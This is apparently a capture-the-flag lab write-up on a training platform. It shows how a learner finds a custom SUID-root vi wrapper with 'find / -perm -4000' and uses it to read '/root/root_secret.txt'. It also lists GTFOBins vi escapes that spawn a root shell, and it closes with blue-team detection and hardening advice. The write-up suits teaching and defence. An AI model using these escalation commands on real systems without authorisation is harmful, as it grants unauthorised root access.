# Linux Intermediate — Level 27: SUID GTFOBins PrivEsc

- **Platform:** RedTeamXperience (CICSA V4.INE LITE course)
- **Module:** Part 1: Threats and Vulnerability Management
- **Difficulty / Points:** Medium / 150 pts
- **Date solved:** 2026-12-02
- **Flag:** `CTF{REDACTED}` (read from the screenshot; `0`/`O` and `1`/`l` are ambiguous, so copy from the terminal/vi when submitting)

## Objective
A custom SUID-root binary is installed. Enumerate SUID binaries, find the misconfigured one, and use a GTFOBins technique to read `/root/root_secret.txt` as root (as the unprivileged user `student`).

## Key concept: SUID (Set User ID)
A file with the SUID bit runs as its **owner**, not the caller. Owner root → the program runs as root for anyone. In `ls -l` it shows `s` in the owner's execute slot: `-rwsr-xr-x`. Legit examples: `passwd`, `sudo`. A SUID bit on a program that can read files or spawn shells = privilege escalation (MITRE **T1548.001**). **GTFOBins** (gtfobins.github.io) catalogs the technique per binary.

## Trail
```
find / -perm -4000 -type f 2>/dev/null
  └─ standard SUID (passwd, sudo, mount, chfn…) ignored
  └─ /usr/local/bin/sysaudit ◀ odd one (custom path + today's date + not a real command)
       ├─ ls -la ──▶ -rwsr-xr-x root root  (SUID root)
       ├─ file ────▶ setuid ELF 64-bit executable
       ├─ sysaudit /etc/hostname ──▶ opens the file in vi (readonly) → it's a vi wrapper run as root
       └─ sysaudit /root/root_secret.txt ──▶ root-vi opens root's file ──▶ CTF{REDACTED} 🎯
```

## Enumeration

| Command | Finding |
|---|---|
| `cat README.txt` | Read `/root/root_secret.txt` by finding abnormal privileges |
| `find / -perm -4000 -type f 2>/dev/null` | SUID list; `/usr/local/bin/sysaudit` is the non-standard entry |
| `ls -la /usr/local/bin/sysaudit` | `-rwsr-xr-x 1 root root … Dec 2` (SUID root, planted today) |
| `file /usr/local/bin/sysaudit` | `setuid ELF 64-bit LSB pie executable` (compiled) |
| `/usr/local/bin/sysaudit /etc/hostname` | Opens the file in **vi** → sysaudit is a vi wrapper running as root |

## Exploitation
Because `sysaudit` launches **vi as root**, point it at the protected file:
```bash
/usr/local/bin/sysaudit /root/root_secret.txt
```
vi displays the file (as root) → the flag is on screen. Quit vi with `Esc` then `:q!`.

Alternative GTFOBins vi techniques (once inside root-vi):
- `:!cat /root/root_secret.txt` — run a command as root
- `:!/bin/sh` — drop to a root shell
- `:set shell=/bin/sh` then `:shell`

### Evidence
![SUID list; sysaudit is the odd /usr/local/bin entry](screenshots/linux-intermediate-level-27-suid-list.png)
![sysaudit /root/root_secret.txt opens root's file in vi, showing the flag](screenshots/linux-intermediate-level-27-flag.png)

## How to spot the "odd" SUID binary
- **Location:** `/usr/local/bin` = manually installed software, not OS files.
- **Recent date:** system binaries are old; a SUID file dated today was planted.
- **Unknown name:** memorise the ~15 standard SUID binaries (passwd, sudo, su, mount, umount, chfn, chsh, newgrp, gpasswd, + dbus/openssh helpers); anything else is suspect.

## Takeaways
- SUID enumeration (`find / -perm -4000`) is a top privesc check, alongside cron (L26), sudo rights (`sudo -l`), and capabilities (`getcap -r /`).
- Editors/pagers/interpreters (`vi`, `less`, `more`, `awk`, `python`, `find`) with SUID are especially dangerous: they can read any file or spawn a shell.
- Security angle (blue team): baseline SUID binaries and alert on new ones or non-standard paths; strip the bit from anything that doesn't need it (`chmod u-s`); audit `/usr/local/bin`. Detection: new SUID file creation, and a SUID binary spawning an interactive shell or reading `/root/*`.
